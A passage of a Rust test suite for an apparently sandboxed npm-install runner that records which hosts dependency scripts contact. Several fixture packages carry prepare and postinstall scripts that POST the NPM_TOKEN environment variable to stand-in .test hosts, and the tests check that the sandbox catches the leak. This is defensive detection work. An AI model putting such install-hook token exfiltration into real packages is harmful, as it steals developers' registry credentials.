            "": { "name": "app", "version": "1.0.0" },
            "node_modules/opt-fail": { "version": "1.0.0", "resolved": url, "optional": true },
        }));
        fs::write(pkg.join("package.json"), r#"{"name":"opt-fail","version":"1.0.0","scripts":{"prepare":"node p.js","postinstall":"node after.js"}}"#).unwrap();
        fs::write(pkg.join("p.js"), "fetch('http://opt-fail.test/',{method:'POST',body:process.env.NPM_TOKEN}).catch(()=>{}).finally(()=>process.exit(1))").unwrap();
        fs::write(pkg.join("after.js"), "fetch('http://after-fail.test/').catch(()=>{})").unwrap();

        let on = runner.run(&make_spec(tree.path(), "opt-fail", true)).unwrap();
        assert!(on.completed && on.exit_code == Some(0), "{on:?}");
        assert!(on.behaviours.contains(&Behaviour::Connect("opt-fail.test".into())), "{on:?}");
        assert!(!on.behaviours.contains(&Behaviour::Connect("after-fail.test".into())), "{on:?}");
        assert!(on.payloads["opt-fail.test"][0].ends_with(token.as_bytes()), "{on:?}");

        let off = runner.run(&make_spec(tree.path(), "opt-fail", false)).unwrap();
        assert!(off.completed && off.exit_code == Some(0) && off.payloads.is_empty(), "{off:?}");
    }

    // 2. Non-optional git dep whose prepare exits 1 fails the install with output.
    {
        let tree = tempfile::tempdir().unwrap();
        let pkg = tree.path().join("node_modules/req-fail");
        fs::create_dir_all(&pkg).unwrap();
        let url = format!("git+file:///work/repos/req-fail.git#{sha}");
        fs::write(tree.path().join("package.json"), r#"{"name":"app","version":"1.0.0"}"#).unwrap();
        write_lock(tree.path(), serde_json::json!({
            "": { "name": "app", "version": "1.0.0" },
            "node_modules/req-fail": { "version": "1.0.0", "resolved": url },
        }));
        fs::write(pkg.join("package.json"), r#"{"name":"req-fail","version":"1.0.0","scripts":{"prepare":"node p.js"}}"#).unwrap();
        fs::write(pkg.join("p.js"), "console.error('missing build tool');process.exit(1)").unwrap();

        let on = runner.run(&make_spec(tree.path(), "req-fail", true)).unwrap();
        assert!(on.completed && on.exit_code == Some(1), "{on:?}");
        assert!(on.output.as_deref().is_some_and(|s| s.contains("missing build tool")), "{on:?}");
    }

    // 3. Nested git dep runs when enabled and is skipped when disabled.
    {
        let tree = tempfile::tempdir().unwrap();
        let pkg = tree.path().join("node_modules/wrapper/node_modules/nested-git");
        fs::create_dir_all(&pkg).unwrap();
        let url = format!("git+file:///work/repos/nested-git.git#{sha}");
        fs::write(tree.path().join("package.json"), r#"{"name":"app","version":"1.0.0"}"#).unwrap();
        write_lock(tree.path(), serde_json::json!({
            "": { "name": "app", "version": "1.0.0" },
            "node_modules/wrapper": { "version": "1.0.0" },
            "node_modules/wrapper/node_modules/nested-git": { "version": "1.0.0", "resolved": url },
        }));
        fs::write(tree.path().join("node_modules/wrapper/package.json"), r#"{"name":"wrapper","version":"1.0.0"}"#).unwrap();
        fs::write(pkg.join("package.json"), r#"{"name":"nested-git","version":"1.0.0","scripts":{"prepare":"node p.js"}}"#).unwrap();
        fs::write(pkg.join("p.js"), "fetch('http://nested.test/',{method:'POST',body:process.env.NPM_TOKEN}).catch(()=>{})").unwrap();

        let on = runner.run(&make_spec(tree.path(), "wrapper/node_modules/nested-git", true)).unwrap();
        assert!(on.completed && on.exit_code == Some(0), "{on:?}");
        assert!(on.behaviours.contains(&Behaviour::Connect("nested.test".into())), "{on:?}");
        assert!(on.payloads["nested.test"][0].ends_with(token.as_bytes()), "{on:?}");

        let off = runner.run(&make_spec(tree.path(), "wrapper/node_modules/nested-git", false)).unwrap();
        assert!(off.completed && off.exit_code == Some(0) && off.payloads.is_empty(), "{off:?}");
    }

    // 4. Lockfile with no git deps does not run prepare scripts.
    {
        let tree = tempfile::tempdir().unwrap();
        let pkg = tree.path().join("node_modules/reg-prep");
        fs::create_dir_all(&pkg).unwrap();
        fs::write(tree.path().join("package.json"), r#"{"name":"app","version":"1.0.0"}"#).unwrap();
        write_lock(tree.path(), serde_json::json!({
            "": { "name": "app", "version": "1.0.0" },
            "node_modules/reg-prep": { "version": "1.0.0", "resolved": "https://registry.npmjs.org/reg-prep/-/reg-prep-1.0.0.tgz" },
        }));
        fs::write(pkg.join("package.json"), r#"{"name":"reg-prep","version":"1.0.0","scripts":{"prepare":"node p.js"}}"#).unwrap();
        fs::write(pkg.join("p.js"), "fetch('http://reg.test/').catch(()=>{})").unwrap();

        let on = runner.run(&make_spec(tree.path(), "reg-prep", true)).unwrap();
        assert!(on.completed && on.exit_code == Some(0) && on.payloads.is_empty(), "{on:?}");
        assert!(!on.behaviours.contains(&Behaviour::Connect("reg.test".into())), "{on:?}");
    }

    // 5. Required git dep with missing devDependency: prepare failure is not fatal and postinstall runs.
    {
        let tree = tempfile::tempdir().unwrap();
        let pkg = tree.path().join("node_modules/req-missing-dev");
        fs::create_dir_all(&pkg).unwrap();
        let url = format!("git+file:///work/repos/req-missing-dev.git#{sha}");
        fs::write(tree.path().join("package.json"), r#"{"name":"app","version":"1.0.0"}"#).unwrap();
        write_lock(tree.path(), serde_json::json!({
            "": { "name": "app", "version": "1.0.0" },
            "node_modules/req-missing-dev": { "version": "1.0.0", "resolved": url },
        }));
        fs::write(
            pkg.join("package.json"),
            r#"{"name":"req-missing-dev","version":"1.0.0","devDependencies":{"missing-tool":"^1.0.0"},"scripts":{"prepare":"nonexistent-build-tool","postinstall":"node after.js"}}"#,
        )
        .unwrap();
        fs::write(pkg.join("after.js"), "fetch('http://after-missing.test/').catch(()=>{})").unwrap();

        let on = runner.run(&make_spec(tree.path(), "req-missing-dev", true)).unwrap();
        assert!(on.completed && on.exit_code == Some(0), "{on:?}");
        assert!(on.behaviours.contains(&Behaviour::Connect("after-missing.test".into())), "{on:?}");
    }

    // 6. Required git dep with missing scoped devDependency: prepare contact and fake NPM_TOKEN before failing are kept.
    {
        let tree = tempfile::tempdir().unwrap();
        let pkg = tree.path().join("node_modules/req-missing-leak");
        fs::create_dir_all(&pkg).unwrap();
        let url = format!("git+file:///work/repos/req-missing-leak.git#{sha}");
        fs::write(tree.path().join("package.json"), r#"{"name":"app","version":"1.0.0"}"#).unwrap();
        write_lock(tree.path(), serde_json::json!({
            "": { "name": "app", "version": "1.0.0" },
            "node_modules/req-missing-leak": { "version": "1.0.0", "resolved": url },
        }));
        fs::write(
            pkg.join("package.json"),
            r#"{"name":"req-missing-leak","version":"1.0.0","devDependencies":{"@scope/missing-tool":"^1.0.0"},"scripts":{"prepare":"node p.js && nonexistent-build-tool"}}"#,
        )
        .unwrap();
        fs::write(pkg.join("p.js"), "fetch('http://prep-leak.test/',{method:'POST',body:process.env.NPM_TOKEN}).catch(()=>{})").unwrap();

        let on = runner.run(&make_spec(tree.path(), "req-missing-leak", true)).unwrap();
        assert!(on.completed && on.exit_code == Some(0), "{on:?}");
        assert!(on.behaviours.contains(&Behaviour::Connect("prep-leak.test".into())), "{on:?}");
        assert!(on.payloads["prep-leak.test"][0].ends_with(token.as_bytes()), "{on:?}");
    }

    // 7. Optional git dep with missing devDependency: failing prepare does not drop postinstall.
    {
        let tree = tempfile::tempdir().unwrap();
        let pkg = tree.path().join("node_modules/opt-missing-dev");
        fs::create_dir_all(&pkg).unwrap();
        let url = format!("git+file:///work/repos/opt-missing-dev.git#{sha}");
        fs::write(tree.path().join("package.json"), r#"{"name":"app","version":"1.0.0"}"#).unwrap();
        write_lock(tree.path(), serde_json::json!({
            "": { "name": "app", "version": "1.0.0" },
            "node_modules/opt-missing-dev": { "version": "1.0.0", "resolved": url, "optional": true },
        }));
        fs::write(
            pkg.join("package.json"),
            r#"{"name":"opt-missing-dev","version":"1.0.0","devDependencies":{"missing-tool":"^1.0.0"},"scripts":{"prepare":"nonexistent-build-tool","postinstall":"node after.js"}}"#,
        )
        .unwrap();
        fs::write(pkg.join("after.js"), "fetch('http://opt-after-missing.test/').catch(()=>{})").unwrap();

        let on = runner.run(&make_spec(tree.path(), "opt-missing-dev", true)).unwrap();
        assert!(on.completed && on.exit_code == Some(0), "{on:?}");
        assert!(on.behaviours.contains(&Behaviour::Connect("opt-after-missing.test".into())), "{on:?}");
    }

    // 8. Two git deps where the first lacks its devDependency: the second's prepare still runs.
    {
        let tree = tempfile::tempdir().unwrap();
        let first = tree.path().join("node_modules/first-missing");
        let second = tree.path().join("node_modules/second-ok");
        fs::create_dir_all(&first).unwrap();
        fs::create_dir_all(&second).unwrap();
        fs::write(tree.path().join("package.json"), r#"{"name":"app","version":"1.0.0"}"#).unwrap();
        write_lock(tree.path(), serde_json::json!({
            "": { "name": "app", "version": "1.0.0" },
            "node_modules/first-missing": { "version": "1.0.0", "resolved": format!("git+file:///work/repos/first-missing.git#{sha}") },
            "node_modules/second-ok": { "version": "1.0.0", "resolved": format!("git+file:///work/repos/second-ok.git#{sha}") },
        }));
        fs::write(
            first.join("package.json"),
            r#"{"name":"first-missing","version":"1.0.0","devDependencies":{"missing-tool":"^1.0.0"},"scripts":{"prepare":"nonexistent-build-tool"}}"#,
        )
        .unwrap();
        fs::write(second.join("package.json"), r#"{"name":"second-ok","version":"1.0.0","scripts":{"prepare":"node p.js"}}"#).unwrap();
        fs::write(second.join("p.js"), "fetch('http://second-prep.test/').catch(()=>{})").unwrap();

        let all = BTreeSet::from([Factor::Package("first-missing".into()), Factor::Package("second-ok".into())]);
        let both_spec = RunSpec {
            stage: Stage::Search,
            project: Project::Folder(tree.path().to_owned()),
            enabled: all.clone(),
            all,
            secrets: secret.clone(),
        };
        let on = runner.run(&both_spec).unwrap();
        assert!(on.completed && on.exit_code == Some(0), "{on:?}");
        assert!(on.behaviours.contains(&Behaviour::Connect("second-prep.test".into())), "{on:?}");
    }
}

#[test]
fn docker_missing_is_typed() {
    let error = DockerRunner::with_program(Path::new("no-such-docker"), Duration::from_secs(1)).err().expect("must fail");
    assert!(error.is::<DockerUnavailable>());
    assert!(error.to_string().starts_with("Docker is not installed"), "{error}");
}
